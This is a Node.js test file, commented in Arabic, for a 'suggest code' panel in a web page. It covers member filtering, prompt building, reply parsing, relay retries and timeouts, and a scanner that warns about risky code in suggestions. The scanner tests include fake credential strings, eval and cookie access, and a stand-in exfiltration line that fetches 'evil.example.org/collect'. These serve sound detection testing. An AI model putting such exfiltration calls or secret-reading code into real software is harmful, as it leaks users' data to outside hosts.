// اختبارات "اقترح كود". بتشغيل: node --test tests/codeprop.test.js
// بتقرأ index.html وبتشغّل الدوال المحددة بين CODEPROP-CORE-START و CODEPROP-CORE-END،
// ومعاها المصفوفة MEMBERS الحقيقية. من غير DOM ومن غير أي اتصال بالريلاي (الـ fetch وهمي).
'use strict';
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const vm = require('node:vm');

const HTML = fs.readFileSync(path.join(__dirname, '..', 'index.html'), 'utf8');
const SCRIPT = /<script>([\s\S]*?)<\/script>/.exec(HTML)[1];
const CORE = /\/\* CODEPROP-CORE-START \*\/([\s\S]*?)\/\* CODEPROP-CORE-END \*\//.exec(SCRIPT)[1];
const UI = /\/\* CODEPROP-UI-START \*\/([\s\S]*?)\/\* CODEPROP-UI-END \*\//.exec(SCRIPT)[1];
const MEMBERS_SRC = /var MEMBERS=\[[\s\S]*?\n\];/.exec(SCRIPT)[0];
const RELAY_SRC = "var RELAY='https://relay.example';";
const RELAY_FN_SRC = /function relayMembers\(\)\{[^\n]*\}/.exec(SCRIPT)[0];

const ctx = vm.createContext({ console });
vm.runInContext(RELAY_SRC + '\n' + MEMBERS_SRC + '\n' + RELAY_FN_SRC + '\n' + CORE, ctx);
const run = (expr) => vm.runInContext(expr, ctx);
const plain = (x) => JSON.parse(JSON.stringify(x));

// عضو تجريبي بحقول حقيقية، ومعاه system بتاع العضو نفسه عشان نتأكد إنه ميتبعتش
const FAKE = {
  id: 'fake-1', name: 'مبرمج تجريبي', role: 'مبرمج · التطوير', dept: 'الهندسة', server: true, needKey: false,
  via: 'groq-qwen', system: 'SECRET_MEMBER_SYSTEM_TEXT',
};

test('سكربت الصفحة بيتفحص بنحو صحيح (syntax)', () => {
  assert.doesNotThrow(() => new vm.Script(SCRIPT));
});

test('ids الصفحة كلها فريدة بعد إضافة اللوحة', () => {
  const ids = [...HTML.matchAll(/\sid="([^"]+)"/g)].map((m) => m[1]);
  assert.equal(new Set(ids).size, ids.length, 'فيه id مكرر');
  for (const id of ['cpBtn', 'cpPanel', 'cpMember', 'cpLang', 'cpTask', 'cpSend', 'cpCode', 'cpCopy', 'cpDown', 'cpToHyv']) {
    assert.ok(ids.includes(id), 'ناقص: ' + id);
  }
});

test('واجهة اقترح كود ماتكتبش نص الرد بـinnerHTML', () => {
  assert.ok(!/innerHTML/.test(UI), 'UI block فيه innerHTML');
  assert.ok(!/\beval\s*\(|new Function\(/.test(CORE + UI), 'الكود نفسه فيه استدعاء eval أو new Function');
});

test('القايمة بتشمل أعضاء السيرفر اللي بيرد عليهم بس، وتستبعد inkling المعطّل', () => {
  const all = plain(run('relayMembers()'));
  const picked = plain(run('cpPickable(relayMembers())'));
  assert.ok(picked.length > 0, 'القايمة فاضية');
  for (const m of picked) {
    assert.equal(m.server, true);
    assert.ok(!m.needKey);
    assert.ok(!['nv-inkling-mini', 'nv-inkling-small'].includes(m.id), 'عضو مستبعد ظهر: ' + m.id);
  }
  assert.ok(picked.length <= all.length);
  const fakeIn = plain(run(`cpPickable([{id:'nv-inkling-mini'},{id:'nv-inkling-small'},{id:'ok-1'}])`));
  assert.deepEqual(fakeIn.map((m) => m.id), ['ok-1']);
});

test('prompt النظام فيه اسم العضو والدور النظيف بس، ومابيتبعتش system بتاع العضو', () => {
  const sys = run(`cpSystem(${JSON.stringify(FAKE)})`);
  assert.ok(sys.includes('مبرمج تجريبي'));
  assert.ok(sys.includes('مبرمج'));
  assert.ok(!sys.includes('التطوير'), 'الدور لازم يتقص عند " · "');
  assert.ok(!sys.includes('SECRET_MEMBER_SYSTEM_TEXT'), 'system بتاع العضو اتبعت');
  assert.ok(sys.includes('بلوك كود واحد'));
  assert.ok(sys.includes('ماتخترعش زمايل'));
  assert.ok(sys.includes('ماتذكرش اسم الموديل'));
});

test('تحليل الرد: أول بلوك كود والشرح لوحده، ومن غير بلوك الكود فاضي', () => {
  const r = plain(run("cpParseReply('شرح قبل\\n```javascript\\nfunction a(){return 1;}\\n```\\nالشرح بعد')"));
  assert.equal(r.code, 'function a(){return 1;}');
  assert.equal(r.lang, 'javascript');
  assert.equal(r.expl, 'شرح قبل\n\nالشرح بعد');
  const none = plain(run("cpParseReply('ماجاش كود خالص')"));
  assert.equal(none.code, '');
  assert.equal(none.expl, 'ماجاش كود خالص');
});

test('فحص الأمان: الكود النضيف ماتحذّرش منه', () => {
  const s = plain(run("cpScan('function add(a, b) {\\n  return a + b;\\n}')"));
  assert.equal(s.hard, false);
  assert.deepEqual(s.soft, []);
});

test('فحص الأمان: شكل التوكن أو المفتاح بيعمل hard', () => {
  const cases = [
    "const t = 'ghp_abcdefghijklmnopqrstuvwxyz123456';",
    "const t = 'github_pat_11AAAAAAA0abcdefghijklmnop';",
    "const k = 'sk-abcdefghijklmnopqrstuvwxyz12';",
    "const a = 'AKIAABCDEFGHIJKLMNOP';",
    "const g = 'AIzaSyA1234567890abcdefghijklmnopqrs';",
    "const password = 'hunter2hunter2hunter2x9';",
    "api_key: 'x7Q9mZ2pL4vR8tN1wB6yC3dF5gH0jK'",
  ];
  for (const c of cases) {
    const s = plain(run(`cpScan(${JSON.stringify(c)})`));
    assert.equal(s.hard, true, 'ماتعلّمش: ' + c);
  }
});

test('فحص الأمان: اسم دالة فيه key من غير قيمة رقمية ماتعتبرش مفتاح', () => {
  const s = plain(run("cpScan('const key = getKeyFromStorage();')"));
  assert.equal(s.hard, false);
});

test('فحص الأمان: eval وcookie وlocalStorage وnew Function بتتحذّر، ومابتتنفذش', () => {
  const s = plain(run("cpScan('eval(x); new Function(\"a\"); document.cookie; localStorage.getItem(\"k\"); sessionStorage[\"z\"]')"));
  assert.equal(s.hard, false);
  assert.equal(s.soft.length, 4);
  assert.ok(s.soft.some((x) => x.includes('eval')));
  assert.ok(s.soft.some((x) => x.includes('new Function')));
  assert.ok(s.soft.some((x) => x.includes('document.cookie')));
  assert.ok(s.soft.some((x) => x.includes('localStorage')));
});

test('فحص الأمان: اتصال بعنوان خارجي بيتحذّر باسم العنوان، والنداء لنفس الموقع لأ', () => {
  const ext = plain(run("cpScan(\"fetch('https://evil.example.org/collect?x=1')\")"));
  assert.ok(ext.soft.some((x) => x.includes('evil.example.org')));
  const same = plain(run("cpScan(\"fetch('/api/items')\")"));
  assert.deepEqual(same.soft, []);
  const xhr = plain(run("cpScan(\"const x=new XMLHttpRequest(); x.open('GET','wss://ws.example.net/a')\")"));
  assert.ok(xhr.soft.some((x) => x.includes('ws.example.net')));
});

test('نص الإرسال للـASK بيبدأ بـ@هايڤ وفيه الكود في بلوك', () => {
  const t = run("cpAskText('مبرمج','py','  اكتب   دالة\\nتجمع  ','print(1)\\n')");
  assert.ok(t.startsWith('@هايڤ [اقتراح كود] مبرمج Python: اكتب دالة تجمع\n```py\n'));
  assert.ok(t.endsWith('print(1)\n```'));
});

test('الكود اللي فيه ``` ماتكسرش البلوك', () => {
  const t = run("cpAskText('م','js','x','a```b')");
  assert.equal(t.split('```').length, 3, 'لازم يفضل بلوك واحد بس');
});

test('حد الحجم: 3500 حرف مسموح، والزيادة لأ', () => {
  assert.equal(run(`cpTooBig('ا'.repeat(3500))`), false);
  assert.equal(run(`cpTooBig('ا'.repeat(3501))`), true);
});

test('طلب الرد: بيبعت provider من m.via وبيبعت system بتاع الاقتراح بس', async () => {
  const sent = [];
  const deps = {
    relay: 'https://relay.example',
    AbortController: globalThis.AbortController,
    fetch: (url, opts) => {
      sent.push({ url, body: JSON.parse(opts.body) });
      return Promise.resolve({ json: () => Promise.resolve({ text: '```js\nx\n```\nشرح' }) });
    },
    setTimeout: () => 1,
    clearTimeout: () => {},
  };
  const out = await runRequest(deps, FAKE, 'js', 'اجمع رقمين');
  assert.equal(out.ok, true);
  assert.equal(sent.length, 1);
  assert.equal(sent[0].url, 'https://relay.example/chat');
  assert.equal(sent[0].body.provider, 'groq-qwen');
  assert.ok(sent[0].body.system.includes('مبرمج تجريبي'));
  assert.ok(!sent[0].body.system.includes('SECRET_MEMBER_SYSTEM_TEXT'));
  assert.equal(sent[0].body.messages.length, 1);
  assert.ok(sent[0].body.messages[0].content.includes('اجمع رقمين'));
});

test('طلب الرد: محاولة تانية بعد الفشل، ورسالة عربي بس لو الاتنين فشلوا', async () => {
  let n = 0;
  const deps = {
    relay: 'https://relay.example',
    AbortController: globalThis.AbortController,
    fetch: () => { n++; return Promise.reject(new TypeError('network down internal')); },
    setTimeout: () => 7,
    clearTimeout: () => {},
  };
  const out = await runRequest(deps, FAKE, 'js', 'اجمع رقمين');
  assert.equal(n, 2, 'لازم تبقى محاولتين بالظبط');
  assert.equal(out.ok, false);
  assert.ok(/[؀-ۿ]/.test(out.msg));
  assert.ok(!/network|TypeError|internal|Error/.test(out.msg), 'خطأ خام ظهر في الرسالة');
});

test('طلب الرد: المحاولة الثانية بتنجح لو الأولى فشلت', async () => {
  let n = 0;
  const deps = {
    relay: 'https://relay.example',
    AbortController: globalThis.AbortController,
    fetch: () => {
      n++;
      if (n === 1) return Promise.resolve({ json: () => Promise.resolve({ error: { code: 'x', message: 'raw' } }) });
      return Promise.resolve({ json: () => Promise.resolve({ text: '```py\nprint(1)\n```\nشرح' }) });
    },
    setTimeout: () => 7,
    clearTimeout: () => {},
  };
  const out = await runRequest(deps, FAKE, 'py', 'اطبع واحد');
  assert.equal(n, 2);
  assert.equal(out.ok, true);
  assert.ok(out.text.includes('print(1)'));
});

test('طلب الرد: مهلة 45 ثانية، والمهلة بتقطع الطلب وبتعدّي على المحاولة التانية', async () => {
  const timers = [];
  let calls = 0;
  const deps = {
    relay: 'https://relay.example',
    AbortController: globalThis.AbortController,
    fetch: (url, opts) => {
      calls++;
      return new Promise((resolve, reject) => {
        opts.signal.addEventListener('abort', () => reject(Object.assign(new Error('aborted'), { name: 'AbortError' })));
      });
    },
    setTimeout: (f, ms) => { timers.push({ f, ms }); return timers.length; },
    clearTimeout: () => {},
  };
  const p = runRequest(deps, FAKE, 'js', 'مهمة');
  await new Promise((r) => setImmediate(r));
  assert.equal(timers.length, 1);
  assert.equal(timers[0].ms, 45000);
  timers[0].f();
  await new Promise((r) => setImmediate(r));
  assert.equal(timers.length, 2, 'المحاولة التانية لازم تبدأ بمهلة جديدة');
  timers[1].f();
  const out = await p;
  assert.equal(calls, 2);
  assert.equal(out.ok, false);
});

// تشغيل cpRequest داخل نفس الـcontext، والـdeps بتتبعت كـobject من الـhost
async function runRequest(deps, m, langKey, task) {
  ctx.__deps = deps;
  ctx.__m = m;
  ctx.__lang = langKey;
  ctx.__task = task;
  return vm.runInContext('cpRequest(__deps, __m, __lang, __task)', ctx);
}
